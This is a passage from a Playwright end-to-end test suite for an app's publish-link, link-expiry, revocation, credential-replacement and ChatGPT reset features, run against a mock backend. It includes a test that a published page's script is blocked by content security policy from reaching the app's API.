  await page.route(/\/api\/v1\/dashboard(\?.*)?$/, async (route) => {
    const response = await route.fetch();
    const body = await response.json();
    if (approved) {
      refreshes += 1;
      body.proposals = body.proposals.filter((p: { kind: string }) => p.kind !== 'sloppod.shown.publish');
    }
    await route.fulfill({ response, json: body });
  });
  await page.goto('/');
  const row = page.getByTestId('dashboard-proposal').filter({ hasText: 'report.html' });
  await row.getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-publish-snapshot')).toBeVisible();
  approved = true;
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect.poll(() => refreshes).toBeGreaterThan(0);
  await expect(detail.getByTestId('published-link-status')).toHaveText('Published: link copied to your clipboard');
  expect(await copiedTexts(page)).toEqual([await detail.getByTestId('published-link-url').textContent()]);
});

test('the owner publishes a shown file from its card, which copies its link, and revokes it in Settings', async ({ page }) => {
  await stubClipboard(page);
  const id = await createSession(page, 'Show: out/notes.txt');
  const card = page.getByTestId('shown-card');
  const releasePublish = await holdRequests(page, /\/shown\/[^/]+\/publish$/);
  await expect(card.getByTestId('shown-copy-link')).toHaveCount(0);
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  // The write starts with the click, before the runtime has made the link.
  await expect.poll(() => startedWrites(page)).toBe(1);
  expect(await copiedTexts(page)).toEqual([]);
  releasePublish();
  await expect(card.getByTestId('published-link-status')).toHaveText('Published: link copied to your clipboard');
  await expect(card.getByTestId('published-link-url')).toHaveText(PUBLIC_LINK);
  expect(await copiedTexts(page)).toHaveLength(1);
  expect((await copiedTexts(page))[0]).toMatch(PUBLIC_LINK);
  // It can be copied again from the card, should something else take the clipboard.
  await card.getByTestId('published-link-copy').click();
  await expect.poll(() => copiedTexts(page)).toHaveLength(2);
  // Once fetched again, the card offers its link to copy.
  await page.reload();
  await card.getByTestId('shown-copy-link').click();
  await expect(card.getByTestId('shown-copy-link')).toHaveText('Copied');
  expect(await copiedTexts(page)).toHaveLength(1);
  expect((await copiedTexts(page))[0]).toMatch(PUBLIC_LINK);
  // Revoked elsewhere while the card still holds it, publishing again finds it ended; publishing anew makes a new link,
  // which the card then offers.
  const old = (await copiedTexts(page))[0];
  const live: { id: string; shown_id: string; revoked_at?: string }[] = await (await page.request.get('/api/v1/publications')).json();
  const [file]: { id: string }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
  await page.request.delete(`/api/v1/publications/${live.find((p) => p.shown_id === file.id && !p.revoked_at)!.id}`);
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await expect(card.getByTestId('shown-publish-error')).toContainText('Its link ended meanwhile');
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('published-link-url')).toHaveText(PUBLIC_LINK);
  await expect(card.getByTestId('published-link-url')).not.toHaveText(old);
  await expect(card.getByTestId('shown-copy-link')).toHaveCount(0);
  expect((await copiedTexts(page))[1]).toBe(await card.getByTestId('published-link-url').textContent());

  await page.goto('/settings#sessions');
  const row = page.getByTestId('publication').filter({ hasText: 'notes.txt' });
  await expect(row).toBeVisible();
  await expect(row).toContainText('not opened yet');
  await row.getByTestId('publication-revoke').click();
  await expect(row).toHaveCount(0);
  const shown: { publication?: unknown }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
  expect(shown[0].publication).toBeUndefined();
});

test("the session's side panel lists its live public links, from a card's publish at once, to open, copy and revoke", async ({ page }) => {
  await stubClipboard(page);
  await page.clock.install();
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Show: out/page.html');
  const panel = await sessionDetails(page);
  const section = panel.getByTestId('session-publications');
  // Nothing published: no section.
  await expect(panel.getByLabel('Work done')).toBeVisible();
  await expect(section).toHaveCount(0);

  const card = page.getByTestId('shown-card');
  await card.getByTestId('shown-publish').click();
  await page.getByTestId('publish-dialog').getByTestId('publish-expiry').selectOption('1');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('published-link-status')).toBeVisible();
  // Listed at once, with no reload, and marked as just published.
  const row = section.getByTestId('session-publication');
  await expect(row).toHaveCount(1);
  await expect(row).toHaveAttribute('data-just', 'true');
  await expect(row.getByTestId('session-publication-just')).toHaveText('just published');
  await expect(row).toContainText('not opened yet');
  await expect(row.getByTestId('session-publication-expiry')).toHaveText(/expires (in 24 hours|tomorrow)$/);

  // Its name opens the file in the pane.
  await row.getByTestId('session-publication-name').click();
  await expect(page.getByTestId('pane-title')).toHaveText('page.html');

  await row.getByTestId('session-publication-copy').click();
  await expect(row.getByTestId('session-publication-copy')).toHaveText('Copied');
  const copied = await copiedTexts(page);
  expect(copied.at(-1)).toBe(await card.getByTestId('published-link-url').textContent());

  // The mark goes after a few minutes; the link stays listed while it's live.
  await page.clock.fastForward('06:00');
  await expect(row).toHaveAttribute('data-just', 'false');
  await expect(row.getByTestId('session-publication-just')).toHaveCount(0);

  // Revoking asks first; cancelled, it stays.
  await row.getByTestId('session-publication-revoke').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Cancel' }).click();
  await expect(row).toHaveCount(1);
  await row.getByTestId('session-publication-revoke').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Revoke' }).click();
  await expect(section).toHaveCount(0);
  // The card no longer offers the ended link.
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');
  await expect(card.getByTestId('shown-copy-link')).toHaveCount(0);
  const shown: { publication?: unknown }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
  expect(shown[0].publication).toBeUndefined();

  // Published again, it expires a day later and leaves the list with no reload.
  await card.getByTestId('shown-publish').click();
  await page.getByTestId('publish-dialog').getByTestId('publish-expiry').selectOption('1');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(row).toHaveCount(1);
  await page.clock.fastForward('25:00:00');
  await expect(section).toHaveCount(0);
});

test("a link published from a card and revoked in Settings stays out of the session's side panel on coming back", async ({ page }) => {
  await stubClipboard(page);
  await page.setViewportSize({ width: 1400, height: 900 });
  const id = await createSession(page, 'Show: out/notes.txt');
  const panel = await sessionDetails(page);
  const card = page.getByTestId('shown-card');
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(panel.getByTestId('session-publication')).toHaveCount(1);

  // Within the app, not a reload: what this tab published is still in memory.
  await page.getByRole('link', { name: 'Settings', exact: true }).first().click();
  await expect(page).toHaveURL(/\/settings$/);
  const row = page.getByTestId('publication').filter({ hasText: 'notes.txt' });
  await row.getByTestId('publication-revoke').click();
  await expect(row).toHaveCount(0);
  await page.goBack();
  await expect(page).toHaveURL(new RegExp(`/sessions/${id}$`));
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');
  await expect((await sessionDetails(page)).getByTestId('session-publications')).toHaveCount(0);
});

test("approving a publish proposal lists its link in the session's side panel without a reload", async ({ page }) => {
  await stubClipboard(page);
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Publish: out/report.html');
  const panel = await sessionDetails(page);
  const section = panel.getByTestId('session-publications');
  await expect(section).toHaveCount(0);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  await expect(detail.getByTestId('proposal-publish-snapshot')).toBeVisible();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(detail.getByTestId('published-link-status')).toBeVisible();
  const link = await detail.getByTestId('published-link-url').textContent();
  await page.keyboard.press('Escape');
  const row = section.getByTestId('session-publication');
  await expect(row).toHaveCount(1);
  await expect(row.getByTestId('session-publication-name')).toHaveText('report.html');
  await expect(row).toHaveAttribute('data-just', 'true');
  await row.getByTestId('session-publication-copy').click();
  await expect.poll(async () => (await copiedTexts(page)).at(-1)).toBe(link);

  // Loaded afresh, it's still listed, without the mark.
  await page.reload();
  await expect((await sessionDetails(page)).getByTestId('session-publication')).toHaveAttribute('data-just', 'false');
});

test('a publish approved here is marked in the side panel though its review was closed before it was carried out', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Publish: out/report.html');
  const panel = await sessionDetails(page);
  await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
  await expect(page.getByTestId('proposal-detail').getByTestId('proposal-publish-snapshot')).toBeVisible();
  const release = await holdRequests(page, /\/proposals\/[^/]+\/approve$/);
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await page.keyboard.press('Escape');
  await expect(page.getByTestId('proposal-detail')).toBeHidden();
  release();
  await expect(panel.getByTestId('session-publication')).toHaveAttribute('data-just', 'true');
});

test('publishing from a card picks how long the link lasts, and publishing again keeps it unless changed', async ({ page }) => {
  const id = await createSession(page, 'Show: out/notes.txt');
  const card = page.getByTestId('shown-card');
  const publication = async () => {
    const shown: { publication?: { id: string; expires_at?: string } }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
    return shown[0].publication;
  };
  await card.getByTestId('shown-publish').click();
  const dialog = page.getByTestId('publish-dialog');
  // The same default and choices as a publish proposal's.
  await expect(dialog.getByTestId('publish-expiry')).toHaveValue('never');
  await dialog.getByTestId('publish-expiry').selectOption('7');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  // Just under seven days from now by the time it's shown.
  await expect(card.getByTestId('shown-publication-expiry')).toHaveText(/^Its link expires (in 7 days|next week)$/);
  const first = await publication();
  const week = Date.parse(first!.expires_at!) - Date.now();
  expect(week).toBeGreaterThan(6.9 * 86_400_000);
  expect(week).toBeLessThanOrEqual(7 * 86_400_000);

  // Again, it keeps the expiry by default.
  await card.getByTestId('shown-publish').click();
  await expect(dialog.getByTestId('publish-expiry')).toHaveValue('keep');
  await expect(dialog.getByTestId('publish-expiry').locator('option[value="keep"]')).toHaveText(/^as it is: expires (in 7 days|next week)$/);
  await expect(dialog.getByTestId('publish-expiry').locator('option[value="never"]')).toHaveCount(0);
  const kept = page.waitForResponse((response) => response.url().endsWith(`/publish/${first!.id}`) && response.request().method() === 'POST');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  // It publishes again at the link it read, which keeps the expiry that link has.
  const keptResponse = await kept;
  const republished: { id: string; expires_at?: string; updated_at: string } = await keptResponse.json();
  expect(republished.id).toBe(first!.id);
  expect(republished.expires_at).toBe(first!.expires_at);

  // Changed elsewhere since the card loaded, keeping it asks again with the new expiry rather than keeping either.
  const later = new Date(Date.now() + 30 * 86_400_000).toISOString();
  await page.request.post(`/api/v1/sessions/${id}/shown/${(await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json())[0].id}/publish`, { data: { expires_at: later } });
  let posts = 0;
  page.on('request', (request) => {
    if (/\/publish(\/[^/]+)?$/.test(request.url()) && request.method() === 'POST') posts++;
  });
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await expect(card.getByTestId('shown-publish-error')).toContainText("Its link's expiry changed meanwhile");
  expect(posts).toBe(0);
  await expect(card.getByTestId('shown-publication-expiry')).toHaveText(/^Its link expires (in 30 days|in 4 weeks|next month)$/);
  await card.getByTestId('shown-publish').click();
  await expect(dialog.getByTestId('publish-expiry').locator('option[value="keep"]')).toHaveText(/^as it is: expires (in 30 days|in 4 weeks|next month)$/);
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await expect.poll(() => posts).toBe(1);
  expect((await publication())?.expires_at).toBe(later);

  // Or changes it.
  await card.getByTestId('shown-publish').click();
  await dialog.getByTestId('publish-expiry').selectOption('1');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await expect(card.getByTestId('shown-publication-expiry')).toHaveText(/^Its link expires (in 24 hours|tomorrow)$/);

  // Loaded from the records, the card takes its own publish's newer expiry over theirs.
  await page.reload();
  await expect(card.getByTestId('shown-publication-expiry')).toHaveText(/^Its link expires (in 24 hours|tomorrow)$/);
  await card.getByTestId('shown-publish').click();
  await dialog.getByTestId('publish-expiry').selectOption('30');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await expect(card.getByTestId('shown-publication-expiry')).toHaveText(/^Its link expires (in 30 days|in 4 weeks|next month)$/);

  await page.goto('/settings#sessions');
  const ofSession = { has: page.locator(`a[href="/sessions/${id}"]`) };
  const row = page.getByTestId('publication').filter(ofSession);
  await expect(row.getByTestId('publication-expiry')).toHaveText(/^, expires (in 30 days|in 4 weeks|next month)$/);
  await row.getByTestId('publication-revoke').click();
  await expect(row).toHaveCount(0);
  // An ended link stays listed, with when it ended.
  await expect(page.getByTestId('publication-ended').filter(ofSession)).toContainText('revoked just now');
});

test('a link past its expiry has ended before the sweep revokes it: the card publishes anew, and Settings lists it as expired', async ({ page }) => {
  const id = await createSession(page, 'Show: out/notes.txt');
  await expect(page.getByTestId('shown-card')).toBeVisible();
  const shown: { id: string }[] = await (await page.request.get(`/api/v1/sessions/${id}/shown`)).json();
  // The mock takes an expiry in the past, which the runtime refuses: a link that ran out and isn't swept yet.
  const expired: { id: string } = await (
    await page.request.post(`/api/v1/sessions/${id}/shown/${shown[0].id}/publish`, { data: { expires_at: new Date(Date.now() - 3_600_000).toISOString() } })
  ).json();
  await page.reload();
  const card = page.getByTestId('shown-card');
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');
  await expect(card.getByTestId('shown-copy-link')).toHaveCount(0);
  await card.getByTestId('shown-publish').click();
  await expect(page.getByTestId('publish-dialog').getByTestId('publish-expiry')).toHaveValue('never');
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('published-link-url')).toBeVisible();
  const list: { id: string; session_id: string; revoked_at?: string }[] = await (await page.request.get('/api/v1/publications')).json();
  const fresh = list.find((p) => p.session_id === id && !p.revoked_at);
  expect(fresh?.id).not.toBe(expired.id);

  // Revoked elsewhere, the card still shows it; keeping its expiry finds it ended and makes no new link.
  await page.request.delete(`/api/v1/publications/${fresh!.id}`);
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await expect(card.getByTestId('shown-publish-error')).toContainText('Its link ended meanwhile');
  // The card drops the dead link, so trying again picks an expiry for a new one.
  await expect(card.getByTestId('shown-copy-link')).toHaveCount(0);
  await expect(card.getByTestId('published-link-url')).toHaveCount(0);
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');
  const after: { session_id: string; revoked_at?: string }[] = await (await page.request.get('/api/v1/publications')).json();
  expect(after.filter((p) => p.session_id === id && !p.revoked_at)).toHaveLength(0);

  await page.goto('/settings#sessions');
  await expect(
    page.getByTestId('publication-ended').filter({ has: page.locator(`a[href="/sessions/${id}"]`) }).filter({ hasText: 'expired' }),
  ).toContainText('expired 1 hour ago');
});

test('a link revoked after the card read it, while it publishes again keeping its expiry, stays ended: no new link', async ({ page }) => {
  const id = await createSession(page, 'Show: out/notes.txt');
  const card = page.getByTestId('shown-card');
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('published-link-url')).toBeVisible();
  const live = async () =>
    ((await (await page.request.get('/api/v1/publications')).json()) as { id: string; session_id: string; revoked_at?: string }[]).filter(
      (p) => p.session_id === id && !p.revoked_at,
    );
  const [first] = await live();

  // The card has read the link again and sent its publish; another tab revokes the link before the runtime has it.
  const republish = new RegExp(`/shown/[^/]+/publish/${first.id}$`);
  const releasePublish = await holdRequests(page, republish);
  const sent = page.waitForRequest(republish);
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish again' }).click();
  await sent;
  await page.request.delete(`/api/v1/publications/${first.id}`);
  releasePublish();
  await expect(card.getByTestId('shown-publish-error')).toContainText('Its link ended meanwhile');
  await expect(card.getByTestId('published-link-url')).toHaveCount(0);
  await expect(card.getByTestId('shown-publish')).toHaveText('Publish');
  expect(await live()).toHaveLength(0);
});

test("publishing when the browser refuses the clipboard says so, and offers the link to copy by hand", async ({ page }) => {
  await stubClipboard(page, true);
  await createSession(page, 'Show: out/notes.txt');
  const card = page.getByTestId('shown-card');
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  const status = card.getByTestId('published-link-status');
  await expect(status).toHaveText("Published. Couldn't copy automatically:");
  await expect(card.getByTestId('published-link-url')).toHaveText(PUBLIC_LINK);
  expect(await copiedTexts(page)).toEqual([]);
  // Refused again, it still says so.
  await card.getByTestId('published-link-copy').click();
  await expect(status).toHaveText("Published. Couldn't copy automatically:");
  // A click of its own, once the browser lets it.
  await page.evaluate(() => ((window as unknown as { refuseClipboard: boolean }).refuseClipboard = false));
  await card.getByTestId('published-link-copy').click();
  await expect(status).toHaveText('Published: link copied to your clipboard');
  expect(await copiedTexts(page)).toEqual([await card.getByTestId('published-link-url').textContent()]);
});

test('with "Copy the link when I publish" off, publishing copies nothing and offers the link to copy', async ({ page }) => {
  await stubClipboard(page);
  await page.goto('/settings#sessions');
  const setting = page.getByTestId('publish-copy-setting');
  await expect(setting).toBeChecked();
  await setting.uncheck();
  await page.reload();
  await expect(page.getByTestId('publish-copy-setting')).not.toBeChecked();

  await createSession(page, 'Show: out/notes.txt');
  const card = page.getByTestId('shown-card');
  await card.getByTestId('shown-publish').click();
  await page.getByRole('dialog').getByRole('button', { name: 'Publish', exact: true }).click();
  await expect(card.getByTestId('published-link-status')).toHaveText('Published:');
  expect(await copiedTexts(page)).toEqual([]);
  await card.getByTestId('published-link-copy').click();
  await expect(card.getByTestId('published-link-status')).toHaveText('Published: link copied to your clipboard');
  expect(await copiedTexts(page)).toHaveLength(1);
});

test('a credential its provider refused needs the owner on the dashboard, and replacing its secret in Settings mends it', async ({ page }) => {
  const added: { id: string } = await (
    await page.request.post('/api/v1/credentials', { data: { kind: 'claude', name: 'refused-account', config: {}, secret: 'old-token' } })
  ).json();
  try {
    await page.request.post('/_mock/reject', { data: { credential: added.id } });
    await page.goto('/');
    const refused = page.getByTestId('dashboard-refused').getByTestId('dashboard-refused-credential');
    await expect(refused).toContainText('refused-account');
    await expect(refused).toContainText('401 Unauthorized');
    await refused.getByRole('link').click();
    // Straight to signing in again: the row, with its form open.
    await expect(page).toHaveURL(new RegExp(`/settings\\?replace=${added.id}#credential-${added.id}$`));
    const row = page.locator(`#credential-${added.id}`);
    await expect(row).toBeInViewport();
    await expect(row.getByTestId('rejected-badge')).toBeVisible();
    await expect(row.getByTestId('credential-rejected')).toContainText('Refused by its provider');
    const form = row.getByTestId('replace-secret-form');
    await form.locator('input').fill('new-token');
    await form.getByRole('button', { name: 'Save' }).click();
    await expect(form).toBeHidden();
    await expect(row.getByTestId('rejected-badge')).toBeHidden();
    await page.goto('/');
    await expect(page.getByTestId('dashboard-refused')).toBeHidden();
  } finally {
    await page.request.delete(`/api/v1/credentials/${added.id}`);
  }
});

test('a site proposed for publishing is reviewed on the files host: its page with its assets, and every file listed', async ({ page }) => {
  await page.setViewportSize({ width: 1400, height: 900 });
  await createSession(page, 'Publish site: site/index.html');
  const card = page.getByTestId('proposal-card');
  await expect(card.getByTestId('proposal-card-title')).toHaveText('Publish the site at index.html at a public link');
  await card.getByRole('button', { name: 'Review' }).click();
  const detail = page.getByTestId('proposal-detail');
  const snapshot = detail.getByTestId('proposal-publish-snapshot');
  // Off the UI's origin, on the preview origin's files host, with nothing that runs.
  await expect(snapshot).toHaveAttribute('src', /^http:\/\/127\.0\.0\.1:\d+\/_sloppod\/auth\?token=/);
  await expect(snapshot).toHaveAttribute('sandbox', 'allow-same-origin');
  // Its relative stylesheet loads from the snapshot.
  const frame = page.frameLocator('[data-testid="proposal-publish-snapshot"]');
  await expect(frame.locator('#styled')).toHaveCSS('color', 'rgb(1, 2, 3)');
  const files = detail.getByTestId('proposal-publish-files').getByRole('listitem');
  await expect(files).toHaveCount(2);
  await expect(files.nth(0)).toContainText('index.html');
  await expect(files.nth(1)).toContainText('style.css');
  // Each file opens in the frame.
  await files.nth(1).getByRole('button').click();
  await expect(frame.locator('body')).toContainText('#styled');
  // Approving says how many files the review listed, which the runtime requires of a site, and stays on its link.
  await page.getByTestId('proposal-approve').click();
  await expect(detail.getByTestId('published-link-url')).toHaveText(/^http:\/\/[^/]+\/public\/[0-9a-f]+\/index\.html$/);
});

test('without previews a site under review frames only its page, fully sandboxed on the UI origin', async ({ page }) => {
  await previewsOff(page, async () => {
    await createSession(page, 'Publish site: site/index.html');
    await page.getByTestId('proposal-card').getByRole('button', { name: 'Review' }).click();
    const snapshot = page.getByTestId('proposal-detail').getByTestId('proposal-publish-snapshot');
    await expect(snapshot).toHaveAttribute('src', /^\/api\/v1\/publications\/snapshots\/[0-9a-f-]+$/);
    await expect(snapshot).toHaveAttribute('sandbox', '');
    await expect(page.getByTestId('proposal-publish-files').getByRole('button')).toHaveCount(0);
    // Each file can still be inspected, as the frozen bytes it would publish.
    const download = page.waitForEvent('download');
    await page.getByTestId('proposal-publish-files').getByRole('listitem').nth(1).getByTestId('proposal-publish-file-download').click();
    const file = await download;
    expect(file.suggestedFilename()).toBe('style.css');
    expect(await readFile((await file.path())!, 'utf8')).toBe('#styled { color: rgb(1, 2, 3) }');
  });
});


/** The policies a published page is served with (ADR 34, 2026-12-22), read from the runtime's source so they can't
 * drift from what this test checks. */
async function publishedPolicies() {
  const source = await readFile(new URL('../../crates/runtime/src/publications.rs', import.meta.url), 'utf8');
  const policy = (name: string) => source.match(new RegExp(`pub const ${name}: &str =\\s*"([^"]+)";`))![1];
  return { csp: policy('CSP'), scripted: policy('SCRIPTED_CSP') };
}

test("a published page's inline script runs on a publish host of its own, and can't reach the API", async ({ page, mockURL }) => {
  const { csp, scripted } = await publishedPolicies();
  const html = `<!doctype html><title>published</title><p id="out">no script</p><script>
    const out = document.getElementById('out');
    out.textContent = 'ran';
    document.addEventListener('securitypolicyviolation', (e) => out.dataset.violated = e.effectiveDirective);
    fetch(${JSON.stringify(`${mockURL}/api/v1/sessions`)}, { credentials: 'include' })
      .then(() => out.dataset.fetched = 'reached', () => out.dataset.fetched = 'refused');
  </script>`;
  const requested: string[] = [];
  page.on('request', (request) => requested.push(request.url()));
  for (const [path, policy] of [['scripted', scripted], ['plain', csp]]) {
    await page.route(`https://publish.example/public/token/${path}.html`, (route) =>
      route.fulfill({ contentType: 'text/html', headers: { 'content-security-policy': policy }, body: html }),
    );
  }

  await page.goto('https://publish.example/public/token/scripted.html');
  const out = page.locator('#out');
  await expect(out).toHaveText('ran');
  await expect(out).toHaveAttribute('data-fetched', 'refused');
  await expect(out).toHaveAttribute('data-violated', 'connect-src');
  // Its origin is opaque: no cookies of its host, and nothing of its own to store.
  expect(await page.evaluate(() => origin)).toBe('null');
  expect(requested.filter((url) => url.includes('/api/'))).toEqual([]);

  // Without the publish host of its own, the page shows with no script run.
  await page.goto('https://publish.example/public/token/plain.html');
  await expect(out).toHaveText('no script');
});

test('any credential takes a new secret in place, and a ChatGPT login for another account only once the owner confirms', async ({ page }) => {
  const auth = (account: string) => JSON.stringify({ tokens: { access_token: 'a', refresh_token: 'r', account_id: account } });
  const login: { id: string } = await (
    await page.request.post('/api/v1/credentials', {
      data: { kind: 'chatgpt', name: 'reviews', config: {}, secret: auth('acct-1') },
    })
  ).json();
  const key: { id: string } = await (
    await page.request.post('/api/v1/credentials', { data: { kind: 'memini', name: 'mem', config: { url: 'https://memini.example' }, secret: 'k1' } })
  ).json();
  try {
    await page.goto('/settings');
    const memini = page.locator(`#credential-${key.id}`);
    await memini.getByRole('button', { name: /^Replace / }).click();
    await memini.getByTestId('replace-secret-form').locator('input').fill('k2');
    await memini.getByTestId('replace-secret-form').getByRole('button', { name: 'Save' }).click();
    await expect(memini.getByTestId('replace-secret-form')).toBeHidden();

    const row = page.locator(`#credential-${login.id}`);
    await row.getByRole('button', { name: /^Replace / }).click();
    const form = row.getByTestId('replace-secret-form');
    await form.locator('textarea').fill(auth('acct-2'));
    await form.getByRole('button', { name: 'Save' }).click();
    const confirm = form.getByTestId('replace-other-account');
    await expect(confirm).toContainText('another ChatGPT account (acct-2)');
    // Confirming is for the login it was about: another one pasted since isn't offered it.
    await form.locator('textarea').fill(auth('acct-3'));
    await expect(confirm).toBeHidden();
    await form.locator('textarea').fill(auth('acct-2'));
    await confirm.getByRole('button', { name: 'Replace it anyway' }).click();
    await expect(form).toBeHidden();
    const stored: { config: { account_id: string } }[] = await (await page.request.get('/api/v1/credentials')).json();
    expect(stored.some((c) => c.config.account_id === 'acct-2')).toBe(true);
  } finally {
    await page.request.delete(`/api/v1/credentials/${login.id}`);
    await page.request.delete(`/api/v1/credentials/${key.id}`);
  }
});

test("a ChatGPT login's reset is used only once its owner confirms, and a retry sends the same request", async ({ page }) => {
  const auth = JSON.stringify({ tokens: { access_token: 'a', refresh_token: 'r', account_id: 'acct-1' } });
  const login: { id: string } = await (
    await page.request.post('/api/v1/credentials', { data: { kind: 'chatgpt', name: 'reviews', config: {}, secret: auth } })
  ).json();
  const inTwoHours = new Date(Date.now() + 2 * 3600_000).toISOString();
  const later = { id: 'later', kind: 'codex_rate_limits', label: null, count: 1, expires_at: null, clears: ['five_hour'], usable_now: null, use_requires_limit: null };
  const first = {
    id: 'first',
    kind: 'codex_rate_limits',
    label: 'Full reset (Weekly + 5 hr)',
    count: 1,
    expires_at: '2030-01-17T12:00:00Z',
    clears: ['five_hour'],
    usable_now: null,
    use_requires_limit: null,
  };
  const quota = (utilization: number, resets: object[] = [later, first]) => ({
    credential_id: login.id,
    kind: 'chatgpt',
    name: 'reviews',
    limited: utilization >= 1,
    resets_at: utilization >= 1 ? inTwoHours : null,
    windows: [{ window: 'five_hour', utilization, resets_at: inTwoHours, status: utilization >= 1 ? 'rejected' : 'allowed' }],
    observed_at: new Date().toISOString(),
    banked_resets: resets.length > 0 ? { count: resets.length, resets, observed_at: new Date().toISOString() } : null,
  });
  const uses = async () => (await (await page.request.get('/_mock/reset-uses')).json()) as { redeem_request_id: string; credit_id?: string }[];
  const answers = (data: object[]) => page.request.post('/_mock/reset-answers', { data });
  try {
    // Barely used: ChatGPT wouldn't allow one, and the UI says why rather than offering it.
    await page.request.post('/_mock/quotas', { data: [quota(0.1)] });
    await answers([]);
    await page.goto('/settings');
    const row = page.locator(`#credential-${login.id}`);
    const use = row.getByTestId('use-reset-button');
    const result = row.getByTestId('use-reset-result');
    const confirm = () => page.getByRole('dialog').getByRole('button', { name: 'Use it' }).click();
    await expect(use).toBeDisabled();
    await expect(row.getByTestId('use-reset-not-allowed')).toContainText('less than 80% left');

    // The login holds resets ChatGPT didn't list: none is offered, since which one it would spend isn't known.
    await page.request.post('/_mock/quotas', { data: [{ ...quota(1), banked_resets: { count: 2, resets: [], observed_at: new Date().toISOString() } }] });
    await expect(row.getByTestId('use-reset-unlisted')).toContainText("hasn't listed");
    await expect(use).toBeDisabled();

    // At its limit it's offered; cancelling the confirmation uses nothing.
    await page.request.post('/_mock/quotas', { data: [quota(1)] });
    await expect(row.getByTestId('use-reset-not-allowed')).toHaveCount(0);
    await use.click();
    const dialog = page.getByRole('dialog');
    await expect(dialog).toContainText('Full reset (Weekly + 5 hr)');
    await expect(dialog).toContainText('2030');
    await expect(dialog).toContainText('five hour');
    await dialog.getByRole('button', { name: 'Cancel' }).click();
    expect(await uses()).toEqual([]);

    // The first try gets no answer; trying again sends the same request, which ChatGPT says got through already. The
    // reset shown is the one sent, though the quota changed while the dialog was open.
    await answers([
      { status: 502, message: "ChatGPT didn't answer" },
      { status: 409, message: 'ChatGPT refused the login: 401 Unauthorized' },
      { outcome: 'already_redeemed' },
    ]);
    await use.click();
    await expect(dialog).toContainText('Full reset (Weekly + 5 hr)');
    await page.request.post('/_mock/quotas', { data: [quota(1, [later])] });
    await expect(row.getByTestId('banked-resets')).toHaveText(/^1 reset$/);
    await confirm();
    await expect(result).toContainText("Couldn't tell whether a reset was used");
    // The quota says the login holds none any more: trying again stays offered.
    await page.request.post('/_mock/quotas', { data: [quota(1, [])] });
    await expect(row.getByTestId('banked-resets')).toHaveCount(0);
    await row.getByTestId('use-reset-again').click();
    // A refusal on trying again doesn't settle what the first try did: the same request stays to try again.
    await expect(result).toContainText("whether the earlier try used a reset still isn't known");
    await row.getByTestId('use-reset-again').click();
    await expect(result).toContainText('an earlier try had got through');
    const tries = await uses();
    expect(tries).toHaveLength(3);
    expect(tries[0].credit_id).toBe('first');
    expect(tries[1]).toEqual(tries[0]);
    expect(tries[2]).toEqual(tries[0]);

    // ChatGPT saying its limits don't allow one is shown as that, and so is its refusing the request.
    await page.request.post('/_mock/quotas', { data: [quota(1)] });
    await answers([{ outcome: 'nothing_to_reset' }, { status: 409, message: 'ChatGPT answered 400 Bad Request' }]);
    await use.click();
    await confirm();
    await expect(result).toContainText('No reset was used: ChatGPT allows');
    await use.click();
    await confirm();
    await expect(result).toContainText('No reset was used: ChatGPT answered 400');
    await expect(row.getByTestId('use-reset-again')).toHaveCount(0);

    // The last reset used: the quota read again comes with the answer, holding none, and what it came to stays shown.
    await page.request.post('/_mock/quotas', { data: [quota(1, [first])] });
    await answers([{ outcome: 'reset', windows_reset: 1 }]);
    await use.click();
    await confirm();
    await expect(result).toContainText('1 window refilled');
    await expect(row.getByTestId('banked-resets')).toHaveCount(0);
    await expect(use).toHaveCount(0);
    const fresh = await uses();
    expect(fresh[0].redeem_request_id).not.toBe(tries[0].redeem_request_id);
  } finally {
